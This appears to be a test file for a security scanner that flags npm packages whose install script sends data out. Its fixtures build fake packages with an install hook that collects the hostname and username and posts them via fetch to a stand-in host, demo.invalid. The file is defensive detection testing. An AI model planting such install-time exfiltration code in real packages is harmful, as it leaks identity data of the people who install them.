import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball, scanPackageTarball } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

const filePath = 'package/example.cjs';
const start = [
  'const os=require("node:os"),a=os.hostname(),b=os.userInfo().username;',
  'const site="https://demo.invalid/submit", u=new URL(site);',
  'const h=new Headers({a}),p=new URLSearchParams({b}),pair=JSON.stringify({a,b});',
].join('\n')+'\n';
const open = 'const r=new Request(site,{method:"post",headers:h,body:p});\n';
const post = 'const send=body=>fetch(site,{method:"POST",body});\n';
function check(body: string) {
  const archive = makeTarball([
    { path:'package/package.json',content:'{"scripts":{"install":"node example.cjs"}}' },
    { path:filePath,content:start+body },
  ]);
  const result = analyzePackageTarball(archive), analysis = result.summary.startupAnalysis!;
  assert.equal(analysis.parsedFiles,1,body);
  assert.ok(!analysis.reviews.some(x=>x.reason==='analysis-limit'),body);
  const hit = result.findings.find(x=>x.ruleId==='content-startup-data-flow');
  assert.doesNotMatch(JSON.stringify([hit,analysis]),/demo\.invalid|submit|content-type/);
  return { archive,result,flow:hit?.startupFlow };
}
function pairs(prefix: string, rows: [string,string][]) {
  for (const [yes,no] of rows) {
    assert.deepEqual(check(prefix+yes).flow?.inputs.map(x=>x.kind).sort(),['account','hostname'],yes);
    assert.equal(check(prefix+no).flow,undefined,no);
  }
}

describe('Fetch Request objects', () => {
  it('snapshots request-local fields and traces only a real fetch call', async () => {
    const sample = check(open+'p.delete("b");h.delete("a");\nfetch(r);');
    assert.deepEqual(sample.flow?.sink,{kind:'http',filePath,line:6});
    assert.deepEqual(await scanPackageTarball(sample.archive),sample.result);
    pairs(open,[
      ['fetch(r)','r.clone()'],
      ['h.set("a","plain");fetch(r)','r.headers.set("a","plain");fetch(r)'],
      ['fetch(r,{body:null})','fetch(r,{body:"fixed"})'],
      ['fetch(r,{headers:undefined})','fetch(r,{headers:{}})'],
      ['fetch(r,{method:"PUT"})','fetch(r,{method:"HEAD"})'],
      ['const x=new Request(r);fetch(x)','const x=new Request(r);fetch(r)'],
      ['fetch(new Request(r,{headers:h}))','fetch(new Request(r,{headers:new Headers()}))'],
      ['const y=r.headers;y.append("A",b);fetch(r)','if(flag)r.headers.delete("A");fetch(r)'],
      ['if(r.method==="POST"&&r.body&&!r.bodyUsed)fetch(r)','if(r.method==="GET"||r.bodyUsed)fetch(r)'],
      ['if(r.headers.has("content-type"))fetch(r)','if(!r.headers.has("content-type"))fetch(r)'],
      ['queueMicrotask(()=>fetch(r));h.delete("a")','queueMicrotask(()=>fetch(r));r.headers.delete("a")'],
    ]);
  });

  it('models single-use bodies, independent clones and consumed streams', () => {
    pairs(open,[
      ['const x=r.clone();r.text();fetch(x)','r.text();fetch(r)'],
      ['const x=r.clone();r.headers.delete("a");fetch(x)','const x=r.clone();x.headers.delete("a");fetch(x)'],
      ['const x=new Request(r,{body:"fixed"});fetch(r)','new Request(r,{body:null});fetch(r)'],
      ['r.text();if(r.bodyUsed)fetch(r,{body:b})','r.text();if(!r.bodyUsed)fetch(r,{body:b})'],
      ['fetch(r.clone())','const f=r.clone;fetch(f())'],
      ['fetch(r)','r.body.getReader();fetch(r)'],
      ['fetch(r)','const x=r.body;x.cancel();fetch(r)'],
      ['fetch(r)','if(flag)r.text();fetch(r)'],
      ['fetch(r)','unknown(r);fetch(r)'],
    ]);
    pairs(post+'const r=new Request(site,{method:"POST",body:pair});',[
      ['r.text().then(send)','r.text();r.text().then(send)'],
      ['r.clone().text().then(send)','send(JSON.stringify(r))'],
      ['fetch(r)','send(String(r))'],
    ]);
  });

  it('keeps destination, fragments and constructor ownership separate', () => {
    pairs('u.searchParams.set("a",a);u.searchParams.set("b",b);',[
      ['const r=new Request(u);u.searchParams.delete("a");fetch(r)','u.searchParams.delete("a");fetch(new Request(u))'],
      ['fetch(new Request(site+"?"+pair))','fetch(new Request(site+"#"+pair))'],
      ['fetch(new Request(site,{headers:{a,b}}))','fetch(new Request("http://localhost",{headers:{a,b}}))'],
      ['const r=new Request(u);fetch(r.url)','const r=new Request(u);fetch(r.url.split("?")[0])'],
      ['const {Request:R,fetch:f}=require("undici");f(new R(u))','const Request=function(){};fetch(new Request(u))'],
      ['fetch(new Request(site,{method:"POST",body:pair}))','fetch(new Request(site,{body:pair}))'],
      ['fetch(new Request(u))','fetch(new Request(u,{method:"TRACE"}))'],
      ['fetch(new Request(u))','fetch(new Request(u,{mode:"no-cors"}))'],
      ['fetch(new Request(u))','const r=new Request(u);r.url="http://localhost";fetch(r)'],
    ]);
  });

  it('compares body transfer to the runtime using only constant in-memory labels', () => {
    const url = 'https://demo.invalid/';
    for (const field of [null,undefined,'new text']) {
      const one = new Request(url,{method:'POST',body:'initial'});
      const other = new Request(one,{body:field});
      const src = open+'const x=new Request(r,{body:'+String(JSON.stringify(field))+'});';
      assert.equal(!!check(src+'fetch(r)').flow,!one.bodyUsed);
      assert.equal(!!check(src+'fetch(x)').flow,one.bodyUsed);
      assert.equal(other.bodyUsed,false);
    }
    for (const method of ['GET','HEAD','get','head']) {
      assert.throws(()=>new Request(url,{method,body:'fixed'}),TypeError);
      assert.equal(check('fetch(site,{method:"'+method+'",body:pair})').flow,undefined);
    }
  });
});
